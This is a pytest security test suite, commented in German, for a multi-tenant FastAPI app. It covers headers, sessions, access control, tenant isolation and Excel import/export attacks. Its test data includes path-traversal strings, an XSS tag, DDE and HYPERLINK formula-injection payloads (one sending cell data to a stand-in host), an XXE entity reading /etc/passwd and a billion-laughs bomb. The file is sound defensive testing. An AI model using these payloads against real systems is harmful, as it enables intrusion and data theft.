"""Sicherheitstests (Pen-Test 10.12.2026): Header, Cookies, Sitzungen, Brute-Force, Zugriffsrechte über alle
Endpunkte, Mandantentrennung (IDOR), Excel-Angriffe (Formel-Injektion, XXE/Billion Laughs, Zip-Bombe) und
Pfad-Traversal. Jeder Befund des Pen-Tests hat hier einen Test."""
import io
import json
import zipfile

import pytest
from fastapi.testclient import TestClient
from openpyxl import load_workbook

from app import excel, model

from .conftest import PASSWORD, client_for, make_user


# ---------------------------------------------------------------- Header und Cookies

def test_security_headers(clients):
    for path in ("/", "/api/me", "/js/main.js", "/healthz"):
        h = clients["editor"].get(path).headers
        assert h["x-content-type-options"] == "nosniff", path
        assert h["x-frame-options"] == "DENY", path
        assert "frame-ancestors 'none'" in h["content-security-policy"], path
        assert "script-src 'self';" in h["content-security-policy"], path
        assert h["referrer-policy"] == "same-origin", path
        assert "camera=()" in h["permissions-policy"], path
    assert clients["editor"].get("/api/me").headers["cache-control"] == "no-store"


def test_hsts_only_with_secure_cookie(env, monkeypatch):
    main, auth, db = env
    assert "strict-transport-security" not in TestClient(main.app).get("/healthz").headers
    monkeypatch.setattr(main, "COOKIE_SECURE", True)
    assert TestClient(main.app).get("/healthz").headers["strict-transport-security"].startswith("max-age=")


def test_session_cookie_flags(env, monkeypatch):
    main, auth, db = env
    monkeypatch.setattr(main, "COOKIE_SECURE", True)
    monkeypatch.setattr(main, "BASE_PATH", "/mythen")
    make_user(db, auth, "keks", "viewer", 1)
    c = TestClient(main.app, base_url="https://testserver")
    r = c.post("/api/login", json={"username": "keks", "password": PASSWORD}, headers={"X-Mythen": "1"})
    cookie = r.headers["set-cookie"].lower()
    for flag in ("httponly", "secure", "samesite=strict", "path=/mythen"):
        assert flag in cookie, flag
    token = r.cookies.get(auth.COOKIE_NAME)
    assert token and len(token) >= 40
    with db.tx() as conn:  # only the hash is stored
        stored = [row[0] for row in conn.execute("SELECT token_hash FROM sessions")]
    assert token not in stored


def test_no_api_docs(clients):
    for path in ("/docs", "/redoc", "/openapi.json"):
        assert clients["root"].get(path).status_code == 404


@pytest.mark.parametrize("path", ["/../app/db.py", "/%2e%2e/app/db.py", "/js/../../app/auth.py", "/..%2fapp%2fmain.py",
                                  "/.env", "/data/mythen.db"])
def test_no_path_traversal(clients, path):
    r = clients["anon"].get(path)
    assert r.status_code == 404 or "import" not in r.text


# ---------------------------------------------------------------- Anmeldung und Sitzungen

def test_login_does_not_reveal_usernames(clients):
    anon = clients["anon"]
    a = anon.post("/api/login", json={"username": "niemand", "password": "falsches-passwort"})
    b = anon.post("/api/login", json={"username": "editor", "password": "falsches-passwort"})
    assert a.status_code == b.status_code == 401 and a.json() == b.json()


def test_password_spraying_is_throttled_per_address(clients):
    anon = clients["anon"]
    for i in range(clients["auth"].MAX_IP_FAILS):
        assert anon.post("/api/login", json={"username": f"user{i}", "password": "Sommer2026!"}).status_code == 401
    r = anon.post("/api/login", json={"username": "editor", "password": PASSWORD})
    assert r.status_code == 429


def test_throttle_table_is_bounded(env, monkeypatch):
    main, auth, db = env
    monkeypatch.setattr(auth, "MAX_TRACKED", 50)
    for i in range(500):
        auth.record_fail(f"zufall{i}")
    assert len(auth._fails) <= 50


def test_oversized_login_fields_rejected(clients):
    r = clients["anon"].post("/api/login", json={"username": "x" * 5000, "password": "y"})
    assert r.status_code == 422


def test_forged_and_expired_sessions(clients):
    main, db = clients["main"], clients["db"]
    forged = TestClient(main.app)
    forged.cookies.set("mythen_session", "erfunden-" + "a" * 40)
    assert forged.get("/api/me").status_code == 401
    with db.tx() as conn:
        conn.execute("UPDATE sessions SET expires_at = 0")
    assert clients["editor"].get("/api/me").status_code == 401


def test_locking_and_reset_end_sessions(clients):
    users = {u["username"]: u["id"] for u in clients["admin"].get(f"/api/t/{clients['A']}/users").json()}
    ed, viewer = clients["editor"], clients["viewer"]
    assert clients["admin"].patch(f"/api/t/{clients['A']}/users/{users['editor']}", json={"active": False}).status_code == 200
    assert ed.get("/api/me").status_code == 401
    assert client_for(clients["main"]).post("/api/login", json={"username": "editor", "password": PASSWORD}).status_code == 401
    r = clients["admin"].patch(f"/api/t/{clients['A']}/users/{users['viewer']}", json={"resetPassword": True})
    assert r.status_code == 200 and r.json()["oneTimePassword"]
    assert viewer.get("/api/me").status_code == 401


def test_password_change_ends_other_sessions(clients):
    main = clients["main"]
    second = client_for(main, "editor")
    r = clients["editor"].post("/api/me/password", json={"current": PASSWORD, "new": "ein-neues-passwort-7"})
    assert r.status_code == 200
    assert second.get("/api/me").status_code == 401
    assert clients["editor"].get("/api/me").status_code == 200


# ---------------------------------------------------------------- Zugriffsrechte

def _tenant_calls(t, hid=1, uid=1):
    return [
        ("GET", f"/api/t/{t}/data", None, "viewer"),
        ("PUT", f"/api/t/{t}/data", {"version": 1, "data": model.empty_dataset()}, "editor"),
        ("POST", f"/api/t/{t}/sample", None, "editor"),
        ("GET", f"/api/t/{t}/excel/template", None, "viewer"),
        ("GET", f"/api/t/{t}/excel/export", None, "viewer"),
        ("GET", f"/api/t/{t}/excel/processes/template", None, "viewer"),
        ("GET", f"/api/t/{t}/excel/processes/export", None, "viewer"),
        ("POST", f"/api/t/{t}/excel/processes/import", None, "editor"),
        ("POST", f"/api/t/{t}/excel/import", None, "editor"),
        ("GET", f"/api/t/{t}/history", None, "admin"),
        ("POST", f"/api/t/{t}/history/{hid}/restore", None, "admin"),
        ("GET", f"/api/t/{t}/audit", None, "admin"),
        ("GET", f"/api/t/{t}/users", None, "admin"),
        ("POST", f"/api/t/{t}/users", {"username": "neuling", "role": "viewer"}, "admin"),
        ("PATCH", f"/api/t/{t}/users/{uid}", {"role": "viewer"}, "admin"),
        ("DELETE", f"/api/t/{t}/users/{uid}", None, "admin"),
        ("GET", f"/api/t/{t}/archimate", None, "viewer"),
        ("GET", f"/api/t/{t}/data/state", None, "viewer"),
        ("POST", f"/api/t/{t}/reference/energie", None, "editor"),
        ("GET", f"/api/t/{t}/scenarios", None, "viewer"),
        ("POST", f"/api/t/{t}/scenarios", {"name": "Szenario Test"}, "editor"),
    ]


RANK = {"viewer": 0, "editor": 1, "admin": 2}


def test_role_matrix_for_every_tenant_endpoint(clients):
    """viewer/editor/admin bekommen genau die Endpunkte ihrer Stufe, sonst 403."""
    a = clients["A"]
    for who in ("viewer", "editor"):
        for method, path, body, need in _tenant_calls(a, uid=999999):
            r = clients[who].request(method, path, json=body)
            if RANK[who] < RANK[need]:
                assert r.status_code == 403, (who, method, path, r.status_code)
            else:
                assert r.status_code not in (401, 403, 404), (who, method, path, r.status_code)


def test_other_tenant_is_invisible(clients):
    """IDOR: badmin (Admin von Firma B) erreicht nichts von Firma A, auch nicht mit gültigen IDs aus A."""
    a = clients["A"]
    clients["editor"].put(f"/api/t/{a}/data", json={"version": 1, "data": model.empty_dataset()})
    hid = clients["admin"].get(f"/api/t/{a}/history").json()[0]["id"]
    uid = {u["username"]: u["id"] for u in clients["admin"].get(f"/api/t/{a}/users").json()}["editor"]
    for method, path, body, _ in _tenant_calls(a, hid, uid):
        assert clients["badmin"].request(method, path, json=body).status_code == 404, (method, path)
    # eigene Mandanten-URL, aber Objekte aus Firma A
    b = clients["B"]
    assert clients["badmin"].post(f"/api/t/{b}/history/{hid}/restore").status_code == 404
    assert clients["badmin"].patch(f"/api/t/{b}/users/{uid}", json={"role": "admin"}).status_code == 404
    assert clients["badmin"].delete(f"/api/t/{b}/users/{uid}").status_code == 404
    for path in (f"/api/t/999999/data", "/api/t/0/data", "/api/t/-1/data"):
        assert clients["badmin"].get(path).status_code == 404
    assert clients["badmin"].get("/api/t/abc/data").status_code == 422


def test_system_endpoints_only_for_superadmin(clients):
    calls = [("GET", "/api/admin/users", None), ("POST", "/api/admin/users", {"username": "x2", "role": "admin"}),
             ("PATCH", "/api/admin/users/1", {"active": False}),
             ("GET", "/api/admin/audit", None), ("POST", "/api/tenants", {"name": "Neu"}),
             ("GET", "/api/admin/backups", None), ("POST", "/api/admin/backups", None),
             ("PATCH", f"/api/tenants/{clients['A']}", {"name": "X"}), ("DELETE", f"/api/tenants/{clients['A']}", None)]
    for who in ("admin", "editor", "viewer", "badmin"):
        for method, path, body in calls:
            assert clients[who].request(method, path, json=body).status_code == 403, (who, method, path)


def test_mass_assignment_ignored(clients):
    """Unbekannte Felder (z. B. isSuperadmin) in Anfragen von Mandanten-Admins verändern nichts."""
    a = clients["A"]
    r = clients["admin"].post(f"/api/t/{a}/users", json={"username": "frech", "role": "viewer", "isSuperadmin": True,
                                                         "is_superadmin": 1})
    assert r.status_code == 201
    uid = r.json()["user"]["id"] if "user" in r.json() else r.json()["id"]
    clients["admin"].patch(f"/api/t/{a}/users/{uid}", json={"isSuperadmin": True, "role": "viewer"})
    accounts = {u["username"]: u for u in clients["root"].get("/api/admin/users").json()}
    assert accounts["frech"]["isSuperadmin"] is False
    assert clients["admin"].post(f"/api/t/{a}/users", json={"username": "x", "role": "superadmin"}).status_code in (400, 422)


def test_dataset_is_stored_verbatim_and_returned_as_json(clients):
    """Skript-Code in Daten wird nur als Text gespeichert und als JSON ausgeliefert (die App setzt ihn als Text)."""
    a = clients["A"]
    data = model.empty_dataset()
    data["applications"] = [{"id": "x", "name": "<img src=x onerror=alert(1)>", "description": "</script><script>"}]
    assert clients["editor"].put(f"/api/t/{a}/data", json={"version": 1, "data": data}).status_code == 200
    r = clients["viewer"].get(f"/api/t/{a}/data")
    assert r.headers["content-type"].startswith("application/json")
    assert r.json()["data"]["applications"][0]["name"] == "<img src=x onerror=alert(1)>"


def test_dataset_size_and_shape_limits(clients, monkeypatch):
    a = clients["A"]
    monkeypatch.setattr(model, "MAX_DATASET_BYTES", 1000)
    big = model.empty_dataset()
    big["applications"] = [{"id": "x", "name": "a" * 2000}]
    assert clients["editor"].put(f"/api/t/{a}/data", json={"version": 1, "data": big}).status_code == 413
    monkeypatch.setattr(model, "MAX_DATASET_BYTES", 20 * 1024 * 1024)
    bad = model.empty_dataset()
    bad["applications"] = [{"name": "ohne id"}]
    assert clients["editor"].put(f"/api/t/{a}/data", json={"version": 1, "data": bad}).status_code == 422
    assert clients["editor"].put(f"/api/t/{a}/data", content=b"{nicht json",
                                 headers={"content-type": "application/json"}).status_code == 422


# ---------------------------------------------------------------- Excel-Angriffe

def test_excel_export_neutralises_formulas(clients):
    """Formel-Injektion: Texte wie '=HYPERLINK(...)' landen als Text in der Excel-Datei, nicht als Formel."""
    a = clients["A"]
    evil = '=HYPERLINK("http://boese.example/?"&A1,"Klick")'
    data = model.empty_dataset()
    data["applications"] = [{"id": "x", "name": "App", "description": evil, "owner": "=1+1", "notes": "=cmd|' /C calc'!A0"}]
    data["zielbilder"] = [{"id": "z", "name": "=2+2", "targetDate": "", "entries": []}]
    assert clients["editor"].put(f"/api/t/{a}/data", json={"version": 1, "data": data}).status_code == 200
    content = clients["viewer"].get(f"/api/t/{a}/excel/export").content
    wb = load_workbook(io.BytesIO(content))
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                assert cell.data_type != "f", (ws.title, cell.coordinate, cell.value)
    with zipfile.ZipFile(io.BytesIO(content)) as z:
        assert not any(b"<f>" in z.read(n) for n in z.namelist() if n.startswith("xl/worksheets/"))
    back = excel.parse_workbook(content)
    assert back.data["applications"][0]["description"] == evil
    assert back.data["zielbilder"][0]["name"] == "=2+2"


def _xlsx_with_sheet_xml(sheet_xml: bytes) -> bytes:
    """Gültige Vorlage, deren erstes Datenblatt durch eigenes XML ersetzt wird."""
    src = zipfile.ZipFile(io.BytesIO(excel.build_workbook(None)))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for item in src.infolist():
            data = src.read(item.filename)
            if item.filename == "xl/worksheets/sheet3.xml":
                data = sheet_xml
            z.writestr(item, data)
    return out.getvalue()


def test_excel_xxe_and_entity_expansion_blocked(clients):
    xxe = (b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>'
           b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1">'
           b'<c r="A1" t="inlineStr"><is><t>&e;</t></is></c></row></sheetData></worksheet>')
    lol = (b'<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
           b'<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>'
           b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1">'
           b'<c r="A1" t="inlineStr"><is><t>&d;</t></is></c></row></sheetData></worksheet>')
    for payload in (xxe, lol):
        result = excel.parse_workbook(_xlsx_with_sheet_xml(payload))
        assert result.data is None and result.errors
        assert "root:" not in json.dumps(result.errors)
        r = clients["editor"].post(f"/api/t/{clients['A']}/excel/import",
                                   files={"file": ("boese.xlsx", _xlsx_with_sheet_xml(payload), "application/octet-stream")})
        assert r.status_code == 200 and not r.json()["ok"]


def test_excel_garbage_and_zip_bomb(clients):
    for content in (b"", b"PK\x03\x04kaputt", b"<html></html>", b"\x00" * 1000):
        assert excel.parse_workbook(content).errors
    # stark komprimierte Datei: viele leere Zeilen -> Zeilenlimit greift, kein Absturz
    out = io.BytesIO()
    src = zipfile.ZipFile(io.BytesIO(excel.build_workbook(None)))
    rows = b"".join(b'<row r="%d"><c r="B%d" t="inlineStr"><is><t>x</t></is></c></row>' % (i, i)
                    for i in range(2, excel.MAX_ROWS + 50))
    sheet = (b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>'
             b'<row r="1"><c r="A1" t="inlineStr"><is><t>ID</t></is></c><c r="B1" t="inlineStr"><is><t>Name</t></is></c></row>'
             + rows + b"</sheetData></worksheet>")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for item in src.infolist():
            z.writestr(item.filename, sheet if item.filename == "xl/worksheets/sheet3.xml" else src.read(item.filename))
    result = excel.parse_workbook(out.getvalue())
    assert any("mehr als" in e for e in result.errors)


def test_validation_errors_do_not_echo_input(clients):
    secret = "geheim-" + "x" * 300
    r = clients["anon"].post("/api/login", json={"username": "editor", "password": secret})
    assert r.status_code == 422 and "geheim" not in r.text and "password" in r.json()["detail"]
    r = clients["anon"].post("/api/login", content=b'{"username":', headers={"content-type": "application/json"})
    assert r.status_code == 422 and "Expecting" not in r.text


def test_no_server_banner_configured():
    from pathlib import Path
    root = Path(__file__).resolve().parent.parent
    assert "--no-server-header" in (root / "Dockerfile").read_text()
    assert "--no-server-header" in (root / "scripts" / "start-local.sh").read_text()
